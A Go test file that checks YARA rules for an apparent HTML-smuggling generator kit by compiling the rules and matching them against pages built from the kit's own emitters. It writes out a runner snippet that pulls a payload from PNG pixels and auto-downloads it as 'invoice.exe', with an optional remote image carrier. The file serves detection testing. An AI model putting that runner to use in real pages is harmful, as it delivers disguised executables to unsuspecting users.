package static

// A YARA rule that compiles but matches nothing is worse than no rule: it reports coverage
// it does not have. `go run ./kitgen detect validate` is a structural lint and has already
// passed a rule that did not compile, so this test does the two things it cannot — compile
// with libyara and MATCH against artifacts assembled from the SHIPPED emitters in
// raccdrop.html, not from a fixture written to satisfy the rules.

import (
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"strings"
	"testing"
)

// emittedIMG runs the generator's own <img>-markup construction for one carrier mode and
// returns the tag it produces. The source is lifted out of raccdrop.html so the test cannot
// drift from what ships.
func emittedIMG(t *testing.T, remote bool) string {
	t.Helper()
	page := string(RaccDropHTML)
	start := strings.Index(page, "if (carrierMode === 'remote') {")
	if start < 0 {
		t.Fatal("the carrier-mode branch is gone from raccdrop.html")
	}
	// Both arms live in one if/else; take through the closing brace of the else.
	end := strings.Index(page[start:], "\n          }\n        } else if (method === 'multi')")
	if end < 0 {
		t.Fatal("could not delimit the carrier-mode if/else")
	}
	branch := page[start : start+end+len("\n          }")]

	mode := "embed"
	if remote {
		mode = "remote"
	}
	script := `
function escapeHTML(s){return String(s).replace(/&/g,'&amp;').replace(/</g,'&lt;')
  .replace(/>/g,'&gt;').replace(/"/g,'&quot;');}
const carrierMode = ` + "`" + mode + "`" + `;
const carrierURL = 'https://raw.githubusercontent.com/example/repo/main/img/banner.png';
const n = { imgId: 'q7x2' };
const c = { url: 'data:image/png;base64,iVBORw0KGgo=', w: 2048, h: 64 };
let data = '';
` + branch + `
console.log(data);
`
	return strings.TrimSpace(runNode(t, script))
}

// assembledPage glues the shipped <img> markup and the shipped extractor into a page with
// the same skeleton the generator emits, so YARA sees the real structure.
func assembledPage(t *testing.T, remote bool) string {
	t.Helper()
	page := string(RaccDropHTML)

	// The extractor source, for a fixed per-build magic.
	extractor := strings.TrimSpace(runNode(t, pngCodecJS+canvasStubJS+
		extractRaccdropFunc(t, page, "pngExtractor")+
		"\nconsole.log(pngExtractor('q7x2',[11,22,33,44]));\n"))

	// The page skeleton, taken from the generator's own template so the surrounding
	// markup is not invented here either.
	skeleton := regexp.MustCompile(`(?s)const genHTML = ` + "`" + `(.*?)` + "`" + `;`).FindStringSubmatch(page)
	if skeleton == nil {
		t.Fatal("could not find the genHTML template in raccdrop.html")
	}
	shell := skeleton[1]
	for _, ph := range []string{
		"${escapeHTML(pageTitle)}", "${manifest}", "${manifestComment}",
		"${pageBody}", "${embeddedPanel}",
	} {
		shell = strings.ReplaceAll(shell, ph, "")
	}
	shell = strings.ReplaceAll(shell, "${payloadMarkup}", emittedIMG(t, remote))
	shell = strings.ReplaceAll(shell, "${runner}",
		"(async()=>{try{let d=await"+extractor+";"+
			"const u=URL.createObjectURL(new Blob([d],{type:'application/octet-stream'}));"+
			"const a=document.createElement('a');a.href=u;a.download='invoice.exe';"+
			"document.body.appendChild(a);a.click();a.remove();}catch(e){console.error(e);}})();")
	shell = strings.ReplaceAll(shell, `<\/script>`, `</script>`)

	// HTML smuggling pages are large because the payload rides inside them; the
	// family rule has a filesize floor, so pad with filler the way a real base64
	// payload would. Padding is inert text, not a rule anchor.
	if !remote {
		shell += "\n<!-- " + strings.Repeat("QUFBQUFBQUFBQUFBQUFBQQ", 600) + " -->\n"
	}
	return shell
}

func runYara(t *testing.T, rulePath, target string) []string {
	t.Helper()
	bin, err := exec.LookPath("yara")
	if err != nil {
		t.Skip("yara not on PATH")
	}
	out, err := exec.Command(bin, "-w", rulePath, target).CombinedOutput()
	if err != nil && len(out) == 0 {
		t.Fatalf("yara failed: %v", err)
	}
	var hits []string
	for _, line := range strings.Split(strings.TrimSpace(string(out)), "\n") {
		if f := strings.Fields(line); len(f) > 0 && f[0] != "" {
			hits = append(hits, f[0])
		}
	}
	return hits
}

func TestRaccdropYaraRulesMatchRealOutput(t *testing.T) {
	rules := filepath.Join("..", "detection", "yara", "raccdrop_html_smuggling.yar")
	if _, err := os.Stat(rules); err != nil {
		t.Fatalf("rule file missing: %v", err)
	}
	dir := t.TempDir()

	has := func(hits []string, want string) bool {
		for _, h := range hits {
			if h == want {
				return true
			}
		}
		return false
	}

	// ── embedded carrier ──
	embedded := filepath.Join(dir, "embedded.html")
	if err := os.WriteFile(embedded, []byte(assembledPage(t, false)), 0o600); err != nil {
		t.Fatal(err)
	}
	hits := runYara(t, rules, embedded)
	for _, want := range []string{
		"RaccDrop_HTML_Smuggling_Blob_Download",
		"RaccDrop_PNG_Pixel_Carrier_Extractor",
	} {
		if !has(hits, want) {
			t.Errorf("an embedded-carrier page did not match %s (hits: %v)", want, hits)
		}
	}
	// It must NOT look like a remote carrier — that rule is critical severity and a
	// false positive on every embedded build would make it useless.
	if has(hits, "RaccDrop_Remote_PNG_Carrier") {
		t.Errorf("the remote-carrier rule fired on an embedded build: %v", hits)
	}

	// ── remote carrier ──
	remote := filepath.Join(dir, "remote.html")
	if err := os.WriteFile(remote, []byte(assembledPage(t, true)), 0o600); err != nil {
		t.Fatal(err)
	}
	hits = runYara(t, rules, remote)
	for _, want := range []string{
		"RaccDrop_Remote_PNG_Carrier",
		"RaccDrop_PNG_Pixel_Carrier_Extractor",
	} {
		if !has(hits, want) {
			t.Errorf("a remote-carrier page did not match %s (hits: %v)", want, hits)
		}
	}

	// ── a benign page must not match ──
	benign := filepath.Join(dir, "benign.html")
	body := `<!DOCTYPE html><html><head><title>Gallery</title></head><body>
<img id="hero" crossorigin="anonymous" src="https://cdn.example.com/hero.png" width="800" height="600">
<canvas id="c"></canvas>
<script>
// A real gallery: reads a cross-origin image to recolour it, and DISPLAYS the result.
const i=document.getElementById('hero'),c=document.getElementById('c');
c.width=i.naturalWidth;c.height=i.naturalHeight;
const x=c.getContext('2d');x.drawImage(i,0,0);
const p=x.getImageData(0,0,c.width,c.height);
for(let k=0;k<p.data.length;k+=4){p.data[k]=255-p.data[k];}
x.putImageData(p,0,0);
</script>
</body></html>` + "\n<!-- " + strings.Repeat("lorem ipsum dolor sit amet ", 500) + " -->"
	if err := os.WriteFile(benign, []byte(body), 0o600); err != nil {
		t.Fatal(err)
	}
	if hits = runYara(t, rules, benign); len(hits) > 0 {
		t.Errorf("a legitimate canvas page matched %v — these rules would be unusable", hits)
	}
}
